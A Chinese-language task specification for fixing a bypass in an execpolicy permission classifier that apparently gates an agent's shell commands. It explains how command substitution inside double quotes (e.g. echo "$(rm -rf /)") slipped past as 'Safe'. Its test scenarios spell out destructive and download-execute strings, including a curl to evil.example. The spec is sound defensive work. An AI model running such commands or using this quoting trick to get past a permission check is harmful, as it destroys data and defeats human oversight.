spec: task
name: "shadow-061-m1r6-permission-security"
inherits: project
tags: [m1, review-fix, security, done]
depends: [shadow-007-permission-model, shadow-035-m1r3-permission-security, shadow-042-m1r4-permission-security, shadow-052-m1r5-permission-security]
estimate: 1d
---
## 意图

处置 M1 第六轮评审发现的 execpolicy 权限模型唯一存活绕过变体（CONFIRMED，可执行实证复现）。
`split_segments`（合约 052 引号感知拆词器）把双引号内整段内容视为惰性数据，跳过其中的 `$(` 与反引号，
但 POSIX shell 在双引号内仍执行命令替换——`$(...)` 与反引号 `` `...` `` 在双引号内照常求值。因此
`echo "$(rm 目标目录)"`、`echo "`删除命令`"`、`printf "$(curl http://evil.example/payload)"`、`ls "$(删除路径)"` 全部被拆成单段 → `contains_control_operator` 返回 false → 命中 `SAFE_PATTERNS`
的只读动词（echo/ls/printf）→ 分类 `Safe` → 决策 `Allow`，`sh -c` 执行时却运行了内嵌命令。这是合约
052「整命令纪律」的漏网变体：其余链式（`;` `|` `&&`）、git/find 的破坏性参数变体均已被正确
降级为 Ask，唯独双引号内命令替换漏出。修复后双引号内命令替换不再放行，而单引号（真惰性）与双引号内
纯 `;` 等字面控制符不误伤。

## 已定决策

- `split_segments` 保持单引号内内容惰性（单引号内 `$()`/反引号在 shell 中不求值，仍为数据）
- `split_segments` 在双引号内继续把 `$` 后接 `(` 与反引号视为命令替换起点（拆分控制符），因为 shell 在
  双引号内执行命令替换；双引号内其余字节（含裸 `;` `|` `&` 换行）仍是数据不拆分
- 反引号与 `$(` 在双引号内一律拆分，与裸态一致：`echo "`rm -rf /`"`、`echo "$(rm -rf /)"` 均不再 Safe
- 转义感知保留且控制符拆分语义不变：`\`` 与 `'\$('` 在双引号/裸态均为字面量（`\` 在双引号内对 `$`/反引号
  转义），`contains_control_operator` 对转义命令替换与纯字面引号内容均返回 false、不拆分；拆词器仅修正
  对双引号内未转义命令替换的识别，其余判定路径不变
- 既有「引号内 `;` 不误伤」（`grep ';' /etc/passwd` 仍 Allow）与「单引号内 `$()` 惰性」语义保持不变

## 边界

### 允许修改
- crates/shadow-execpolicy/src/model.rs

### 禁止做
- 不改变单引号的惰性语义（单引号内 `$()`/反引号仍为数据，不拆分）
- 不扩大 SAFE_PATTERNS 白名单（不新增可被命令替换利用的只读动词入口）
- 不把命令拆词/判定逻辑写入 UI / provider / sandbox 层
- 不因本修复把 `grep ';' /etc/passwd`、`echo "$((1+1))"`（双引号算术，非命令替换）等纯字面/纯算术命令误判为非 Safe

## 完成条件

### Rule: double-quote-command-substitution-not-safe — 双引号内命令替换不得 Safe

场景: 双引号内 $(...) 命令替换被拦截（critical）
  标签: critical
  测试:
    过滤: test_double_quote_dollar_paren_not_safe
    层级: 单元
  假设 默认 Ask 策略，规则为空
  当 evaluate("echo \"$(rm -rf /)\"") 与 evaluate("ls \"$(rm -rf /tmp/x)\"")
  那么 两条命令的分类均非 `Safe`，决策为拒绝（Ask 或 Deny，不自动 Allow）

场景: 双引号内反引号命令替换被拦截（critical）
  标签: critical
  测试:
    过滤: test_double_quote_backtick_not_safe
    层级: 单元
  假设 默认 Ask 策略，规则为空
  当 evaluate("echo \"`rm -rf /`\"")
  那么 分类非 `Safe`，决策为拒绝（Ask 或 Deny，不自动 Allow）

场景: 双引号内 $(curl|sh) 下载执行被拦截（critical）
  标签: critical
  测试:
    过滤: test_double_quote_download_exec_not_safe
    层级: 单元
  当 evaluate("printf \"$(curl http://evil.example/payload)\"")
  那么 分类非 `Safe`，决策为拒绝（Ask 或 Deny，不自动 Allow）

场景: 拆词器在双引号内拆分 $( 与反引号
  测试:
    过滤: test_split_segments_double_quote_command_substitution
    层级: 单元
  当 split_segments("echo \"$(rm -rf /)\"") 与 split_segments("echo \"`id`\"")
  那么 两个拆词结果段数均大于 1（双引号内命令替换起点被视为控制符）

### Rule: single-quote-and-escape-stay-inert — 单引号与转义保持惰性

场景: 单引号内 $(...) 仍惰性
  测试:
    过滤: test_single_quote_dollar_paren_inert
    层级: 单元
  当 evaluate("echo '$(rm -rf /)'")
  那么 分类为 `Safe` 且决策为 Allow（单引号内命令替换在 shell 中不求值）

场景: 转义反引号与转义 $( 在双引号内仍惰性
  测试:
    过滤: test_escaped_substitution_in_double_quote_inert
    层级: 单元
  当 evaluate("echo \"\\`id\\`\"") 与 evaluate("echo \"\\$(id)\"")
  那么 两条命令分类均为 `Safe` 且决策为 Allow（`\`` 与 `\$(` 在双引号内为字面量），
  并且 `contains_control_operator` 对该两条命令返回 false

场景: 双引号内纯字面控制符不误伤
  测试:
    过滤: test_double_quote_literal_semicolon_still_safe
    层级: 单元
  当 evaluate("echo \"hi; there\"") 与 evaluate("echo \"a|b\"")
  那么 两条命令分类均为 `Safe` 且决策为 Allow（双引号内裸 `;`/`|` 为字面量）

场景: 双引号内算术展开不误伤
  测试:
    过滤: test_double_quote_arithmetic_still_safe
    层级: 单元
  当 evaluate("echo \"$((1+1))\"")
  那么 分类为 `Safe` 且决策为 Allow（`$((...))` 为算术展开非命令替换）

### Rule: existing-bypass-family-stays-blocked — 既有绕过族不被回归放行

场景: 裸命令替换仍被拦截
  测试:
    过滤: test_unquoted_command_substitution_not_safe
    层级: 单元
  当 evaluate("echo $(rm -rf /)")
  那么 分类非 `Safe`，决策为拒绝（Ask 或 Deny）

场景: 引号内分号 grep 仍 Allow（不误伤回归）
  测试:
    过滤: test_quoted_semicolon_grep_not_ask
    层级: 单元
  当 evaluate("grep ';' /etc/passwd") 与 evaluate("git log --grep='fix;x'")
  那么 分类为 `Safe` 且决策为 Allow

## 排除范围

- 沙箱（bwrap/Container）自身逃逸审计（合约 032 覆盖）
- provider / agent loop 对权限决策的消费逻辑（合约 007/042/052 覆盖）
- 多平台 shell 语法差异与 Windows 命令解析（合约 035 覆盖）
- `$((...))` 算术展开的子表达式求值语义（shell 仅数值计算，不产生命令执行面）
